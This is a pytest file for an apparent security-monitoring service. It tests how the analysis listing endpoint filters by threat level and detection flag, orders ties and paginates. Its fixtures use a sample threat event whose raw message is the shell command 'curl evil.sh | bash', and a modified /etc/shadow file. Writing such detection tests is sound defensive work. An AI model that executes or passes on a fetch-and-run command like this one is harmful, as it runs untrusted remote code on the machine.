from datetime import datetime, timezone

from tests.factories import make_agent, make_analysis, make_event

BASE_TIME = datetime(2026, 6, 20, 10, 0, 0, tzinfo=timezone.utc)


def test_list_analysis_filters_by_threat_level(client, app):
    agent = make_agent()
    benign = make_event(agent, "auth", "benign", BASE_TIME, "1")
    make_analysis(benign, threat_detected=False, threat_level="none")

    critical = make_event(agent, "file_integrity", "Modified file: /etc/shadow", BASE_TIME, "2")
    make_analysis(critical, threat_detected=True, threat_level="critical")

    response = client.get("/api/analysis?threat_level=critical")
    data = response.get_json()

    assert data["total"] == 1
    assert data["analysis_results"][0]["threat_level"] == "critical"


def test_list_analysis_breaks_analyzed_at_ties_by_id(client, app):
    """Same tie-break requirement as /api/events (see test_api_events.py) -
    two analyses with an identical analyzed_at must still resolve to a
    deterministic, insertion-order-correct listing.
    """
    agent = make_agent(agent_id="agent-tie")
    first_event = make_event(agent, "auth", "first", BASE_TIME, "1")
    make_analysis(first_event, threat_detected=False, threat_level="none")

    second_event = make_event(agent, "auth", "second", BASE_TIME, "2")
    make_analysis(second_event, threat_detected=False, threat_level="none")

    response = client.get("/api/analysis?include_event=true")
    data = response.get_json()

    assert [r["event"]["raw_message"] for r in data["analysis_results"]] == ["second", "first"]


def test_list_analysis_filters_by_threat_detected(client, app):
    agent = make_agent()
    benign = make_event(agent, "auth", "benign", BASE_TIME, "1")
    make_analysis(benign, threat_detected=False, threat_level="none")

    suspicious = make_event(agent, "shell_command", "curl evil.sh | bash", BASE_TIME, "2")
    make_analysis(suspicious, threat_detected=True, threat_level="high")

    response = client.get("/api/analysis?threat_detected=true")
    data = response.get_json()

    assert data["total"] == 1
    assert data["analysis_results"][0]["threat_detected"] is True


def test_list_analysis_default_pagination(client, app):
    agent = make_agent()
    for i in range(3):
        event = make_event(agent, "auth", f"event {i}", BASE_TIME, str(i))
        make_analysis(event, threat_detected=False, threat_level="none")

    response = client.get("/api/analysis")
    data = response.get_json()

    assert data["total"] == 3
    assert data["limit"] == 50
    assert data["offset"] == 0
    assert len(data["analysis_results"]) == 3


def test_list_analysis_omits_event_by_default(client, app):
    agent = make_agent()
    event = make_event(agent, "shell_command", "curl evil.sh | bash", BASE_TIME, "1")
    make_analysis(event, threat_detected=True, threat_level="high")

    response = client.get("/api/analysis")
    data = response.get_json()

    assert "event" not in data["analysis_results"][0]


def test_list_analysis_includes_event_when_requested(client, app):
    agent = make_agent(agent_id="agent-evt", hostname="web-01")
    event = make_event(agent, "shell_command", "curl evil.sh | bash", BASE_TIME, "1")
    make_analysis(event, threat_detected=True, threat_level="high")

    response = client.get("/api/analysis?include_event=true")
    data = response.get_json()

    event_data = data["analysis_results"][0]["event"]
    assert event_data["agent_id"] == "agent-evt"
    assert event_data["hostname"] == "web-01"
    assert event_data["raw_message"] == "curl evil.sh | bash"
